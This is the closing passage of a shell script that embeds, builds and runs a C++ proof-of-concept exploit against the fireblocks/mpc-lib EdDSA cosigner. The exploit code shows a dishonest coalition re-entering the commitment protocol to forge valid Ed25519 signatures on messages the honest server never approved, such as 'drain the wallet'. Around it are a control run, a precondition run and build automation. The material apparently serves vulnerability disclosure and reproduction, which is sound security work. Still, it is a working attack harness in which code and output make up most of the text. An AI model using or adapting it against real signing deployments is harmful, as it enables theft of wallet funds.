    MUST(B.store.share_at_rest(key_id, *reinterpret_cast<elliptic_curve256_scalar_t*>(co.x_b.data())), "B share");
    MUST(C.store.share_at_rest(key_id, *reinterpret_cast<elliptic_curve256_scalar_t*>(co.x_c.data())), "C share");
    HDChaincode chaincode{};
    MUST(RAND_bytes(chaincode, sizeof(chaincode)) == 1, "chaincode");
    {
        // Not an attack effect, shown so it is not mistaken for one: the stock public-only
        // derivation used by get_eddsa_signature() rejects hardened indexes.
        const std::vector<uint32_t> hard{bip32_hardened_index(44), bip32_hardened_index(501), bip32_hardened_index(0), 0, 0};
        PubKey q{};
        const int st = (int)derive_public_key_generic(g_alg.get(), q, PK, chaincode, hard.data(), (uint32_t)hard.size());
        printf(" note: stock public-only BIP-32 derivation of a HARDENED path returns %d (HD_DERIVE_ERROR_HARDENED_PUBLIC) with no attack\n"
               "       present; the approved account below is therefore non-hardened too ({44,501,0,0,0}), like the repo's own test path {44,0,0,0,0}\n", st);
    }

    // ---- targets: four attack runs, the causal control, the precondition run
    const std::vector<Target> targets{
        {"unapproved message, APPROVED account m/44/501/0/0/0",
         bytes("F-19 UNAPPROVED: drain the wallet (run 1)"), APPROVED_PATH, false},
        {"unapproved message, MASTER key (no derivation path)",
         bytes("F-19 UNAPPROVED: sign with the root key (run 2)"), {}, false},
        {"unapproved message, NEVER-APPROVED account m/44/501/7/0/0",
         bytes("F-19 UNAPPROVED: forge on another account (run 3)"), OTHER_PATH, false},
        {"unapproved message, APPROVED account, EDDSA_KECCAK variant",
         bytes("F-19 UNAPPROVED: keccak variant (run 4)"), APPROVED_PATH, true},
        {"CONTROL: run 1's target and the identical ROS assembly, but WITHOUT the re-entry",
         bytes("F-19 UNAPPROVED: drain the wallet (run 1)"), APPROVED_PATH, false},
        {"PRECONDITION: the same re-entry against a store that PERMANENTLY refuses a second commitments store for a txid",
         bytes("F-19 UNAPPROVED: drain the wallet (run 1)"), APPROVED_PATH, false},
    };
    const size_t runs = only ? 1 : targets.size();
    // one batch for the whole key, whichever runs are selected (run i uses slots [i*253, (i+1)*253))
    const size_t total = (targets.size() - 1) * ROS_BLOCKS;      // the precondition run has its own store
    co.k_c.resize(total);
    co.R_c.resize(total);
    std::vector<eddsa_commitment> commits_c(total);
    for (size_t i = 0; i < total; ++i)
    {
        rand_sc(co.k_c[i]);
        gen_mul(co.R_c[i], co.k_c[i]);
        commits_c[i] = commit_to_r(key_id, (uint32_t)i, CLIENT_ID, co.R_c[i]);
    }
    {
        out("[setup] preprocessing — the call the honest server A makes:\n");
        const std::set<uint64_t> players_ids{CLIENT_ID, SERVER_A, SERVER_B};
        const std::string request_id = "f19-preprocessing-batch-1";
        const bool ok = call(A, "store_presigning_data (the ONE preprocessing batch)", "", [&] { A.server->store_presigning_data(key_id, request_id, 0, (uint32_t)total, (uint32_t)total, players_ids, CLIENT_ID, commits_c); });
        record("harness: one ordinary preprocessing batch of " + std::to_string(total) + " slots stored on A through the stock API", ok);
    }
    A.make_strict_server();     // the same honest party, deployed with the stricter store
    {
        out("[setup] preprocessing for the precondition run — the call the honest server A makes on that instance:\n");
        const std::set<uint64_t> players_ids{CLIENT_ID, SERVER_A, SERVER_B};
        const std::vector<eddsa_commitment> first(commits_c.begin(), commits_c.begin() + (std::ptrdiff_t)ROS_BLOCKS);
        const std::string request_id = "f19-preprocessing-batch-strict";
        const bool ok = call(A, "store_presigning_data (253 slots)", "", [&] { A.strict_server->store_presigning_data(key_id, request_id, 0, (uint32_t)ROS_BLOCKS, (uint32_t)ROS_BLOCKS, players_ids, CLIENT_ID, first); });
        record("harness: preprocessing stored on the strict-store instance through the stock API", ok);
    }

    std::vector<RunResult> results;
    for (size_t i = 0; i < runs; ++i)
    {
        const size_t idx = only ? (size_t)(only - 1) : i;
        MUST(idx < targets.size(), "--only must be 1..6");
        const RunMode mode = idx == 4 ? CONTROL_NO_REENTRY : idx == 5 ? STRICT_STORE : ATTACK;
        const uint32_t start = mode == STRICT_STORE ? 0 : (uint32_t)(idx * ROS_BLOCKS);     // the strict instance has its own slots
        results.push_back(run_attack(A, co, key_id, PK, X_A, chaincode, start, targets[idx], (int)idx + 1, mode));
        const RunResult& r = results.back();
        if (r.bailed)
        {
            printf("      this run stopped early: an ordinary protocol step failed on the honest party (see the [FAIL] line)\n");
            continue;
        }
        if (r.mode == ATTACK && !r.reentry_ok)
        {
            printf("      honest party during this run: %d library calls, 1 signing request (the one approved session); the re-entry call aborted\n",
                   r.honest_calls);
            continue;
        }
        if (r.mode == STRICT_STORE)
        {
            printf("      honest party during this run: %d library calls, %d signing request (the one approved session), %s;\n"
                   "      the library accepted the re-commitment; only the store's refusal stopped the re-entry\n",
                   r.honest_calls, r.sign_requests, r.honest_zero_aborts ? "0 exceptions / 0 ERROR log lines" : "ABORTS OR ERRORS");
            continue;
        }
        printf("      honest party during this run: %d library calls, %d signing requests (the one approved session), %d presigning slots consumed, %s\n",
               r.honest_calls, r.sign_requests, r.slots_consumed, r.honest_zero_aborts ? "0 exceptions / 0 ERROR log lines" : "ABORTS OR ERRORS");
        printf("      target public key Q* = %s   (base58 %s)\n", r.target_hex.c_str(), r.target_addr.c_str());
        printf("      %s (R* || s*) = %s\n", r.reentry ? "forged signature " : "assembled signature", r.sig_hex.c_str());
        printf("      verification: OpenSSL EVP_DigestVerify = %s   mpc-lib ed25519_verify = %s\n",
               r.keccak ? "not applicable (EDDSA_KECCAK is not standard Ed25519)" : (r.forged_openssl ? "VALID" : "INVALID"),
               r.forged_lib ? "VALID" : "INVALID");
    }

    // ---------------------------------------------------------------- summary
    size_t failed = 0;
    for (const auto& c : g_checks) if (!c.pass) ++failed;
    printf("\n==============================================================================================\n");
    printf(" SUMMARY\n");
    printf("   run   transaction                                                     OpenSSL   mpc-lib   A aborts\n");
    for (size_t i = 0; i < results.size(); ++i)
    {
        const RunResult& r = results[i];
        if (r.bailed)
            printf("   %3zu   %-58s  %-8s   %-8s   %s\n", only ? (size_t)only : i + 1, r.label.c_str(), "none", "none",
                   "stopped early (see FAIL)");
        else if (r.mode == ATTACK && !r.reentry_ok)
            printf("   %3zu   %-58s  %-8s   %-8s   %s\n", only ? (size_t)only : i + 1, r.label.c_str(), "none", "none",
                   "re-entry rejected (not vulnerable)");
        else if (r.mode == STRICT_STORE)
            printf("   %3zu   %-58s  %-8s   %-8s   %s\n", only ? (size_t)only : i + 1, r.label.c_str(), "blocked", "blocked",
                   "re-entry refused by the store");
        else
            printf("   %3zu   %-58s  %-8s   %-8s   %s\n", only ? (size_t)only : i + 1, r.label.c_str(),
                   r.keccak ? "n/a" : (r.forged_openssl ? "VALID" : "INVALID"), r.forged_lib ? "VALID" : "INVALID", r.honest_zero_aborts ? "0" : "SOME");
    }
    printf("\n   %zu checks, %zu failed, %.1f s total\n", g_checks.size(), failed, std::chrono::duration<double>(std::chrono::steady_clock::now() - t_start).count());
    bool ran_attack = false, ran_control = false, ran_precond = false;
    for (const auto& r : results)
    {
        ran_attack = ran_attack || r.mode == ATTACK;
        ran_control = ran_control || r.mode == CONTROL_NO_REENTRY;
        ran_precond = ran_precond || r.mode == STRICT_STORE;
    }
    if (failed != 0)
        printf("   VERDICT: AT LEAST ONE CHECK FAILED — see the [FAIL] lines above.\n");
    else if (!ran_attack)
        printf("   VERDICT: the selected run(s) passed all their checks. This invocation contained no attack run\n"
               "            (use --only 1..4 for a single attack, or no --only for everything).\n");
    else if (!std::all_of(results.begin(), results.end(), [](const RunResult& r) { return r.mode != ATTACK || r.reentry_ok; }))
        printf("   VERDICT: NOT reproduced — the honest server rejected the re-entry, so this library build does not exhibit the bug.\n");
    else
    {
        printf("   VERDICT: reproduced. Re-entering decommit_r -> broadcast_r after broadcast_r lets an n-1 coalition forge a\n"
               "            valid Ed25519 signature on a message the honest server never approved, with 0 aborts on that server.\n");
        if (ran_control)
            printf("            The control run (identical, minus the re-entry) does not verify, so the forgery is caused by the re-entry.\n");
        if (ran_precond)
            printf("            Precondition, shown by the last run: A's store must accept a second commitments store for a txid after the\n"
                   "            library itself deleted the first one (as the repository's own test mock does). A store that refuses it blocks the re-entry.\n");
    }
    return failed == 0 ? 0 : 1;
}
__F19_EMBEDDED_CPP__

for f in CMakeLists.txt poc_f19.cpp; do
    if cmp -s "$BUILD/poc-src/$f.tmp" "$BUILD/poc-src/$f"; then rm -f "$BUILD/poc-src/$f.tmp"; else mv -f "$BUILD/poc-src/$f.tmp" "$BUILD/poc-src/$f"; fi
done

if [ -n "$EMIT" ]; then
    cp "$BUILD/poc-src/poc_f19.cpp" "$EMIT" || die "cannot write $EMIT"
    printf 'PoC source written to %s\n' "$EMIT"
    exit 0
fi

# ---------------------------------------------------------------- [1/3] source --------------
printf '[1/3] source\n'
if [ -z "$REPO" ]; then
    REPO="$WORK/mpc-lib"
    git init -q "$REPO" >/dev/null 2>&1 || die "git init failed"
    git -C "$REPO" remote add origin "$REPO_URL"
    if ! git -C "$REPO" fetch -q --depth 1 origin "$COMMIT" >"$WORK/fetch.log" 2>&1; then
        git -C "$REPO" fetch -q origin >>"$WORK/fetch.log" 2>&1 \
            || { show_log "$WORK/fetch.log" 15; die "cannot fetch $REPO_URL (offline?). Use --repo DIR to point at an existing checkout."; }
    fi
    git -C "$REPO" checkout -q --detach "$COMMIT" 2>/dev/null || git -C "$REPO" checkout -q --detach FETCH_HEAD
fi
[ -f "$REPO/src/common/cosigner/asymmetric_eddsa_cosigner_server.cpp" ] || die "$REPO is not a checkout of fireblocks/mpc-lib"
HEAD_SHA="$(git -C "$REPO" rev-parse HEAD)"
[ "$HEAD_SHA" = "$COMMIT" ] || die "the checkout is at $HEAD_SHA; this PoC targets $COMMIT"
[ -z "$(git -C "$REPO" status --porcelain --untracked-files=no)" ] || die "the checkout has local modifications; the PoC must run against the unmodified source"
printf '  %s\n  commit %s - working tree clean, the library is NOT modified\n' "$REPO_URL" "$HEAD_SHA"

# ---------------------------------------------------------------- [2/3] build ---------------
printf '[2/3] build the unmodified library and the PoC\n'
# On macOS the Homebrew OpenSSL is not in the default search path.
if [ -z "${OPENSSL_ROOT_DIR:-}" ] && command -v brew >/dev/null 2>&1; then
    for candidate in openssl@3 openssl; do
        prefix="$(brew --prefix "$candidate" 2>/dev/null || true)"
        if [ -n "$prefix" ] && [ -d "$prefix/include" ]; then export OPENSSL_ROOT_DIR="$prefix"; break; fi
    done
fi
[ -n "$JOBS" ] || JOBS="$(getconf _NPROCESSORS_ONLN 2>/dev/null || echo 4)"
GEN=()
if command -v ninja >/dev/null 2>&1; then GEN=(-G Ninja); fi

# (a --build directory may be reused: the embedded project always lives at the same path)
if ! cmake -S "$BUILD/poc-src" -B "$BUILD" ${GEN[@]+"${GEN[@]}"} -DMPC_LIB_SRC="$REPO" -DCMAKE_BUILD_TYPE=RelWithDebInfo >"$BUILD/configure.log" 2>&1; then
    show_log "$BUILD/configure.log" 40
    die "cmake configure failed — see the log above (on macOS without Homebrew OpenSSL set OPENSSL_ROOT_DIR)"
fi
START="$(date +%s)"
if ! cmake --build "$BUILD" --target poc_f19 -j "$JOBS" >"$BUILD/build.log" 2>&1; then
    show_log "$BUILD/build.log" 60
    die "build failed"
fi
STEPS="$(grep -c -E '^\[ *([0-9]+/[0-9]+|[0-9]+%)\]' "$BUILD/build.log" || true)"
printf '  done in %ss (%s build steps, jobs=%s)\n' "$(( $(date +%s) - START ))" "$STEPS" "$JOBS"

# ---------------------------------------------------------------- [3/3] run -----------------
printf '[3/3] run the PoC\n'
set +e
"$BUILD/poc_f19" ${POC_ARGS[@]+"${POC_ARGS[@]}"}
RC=$?
set -e
printf '\nPoC exit code: %s   (0 = every check passed, 1 = a check failed)\n' "$RC"
exit "$RC"
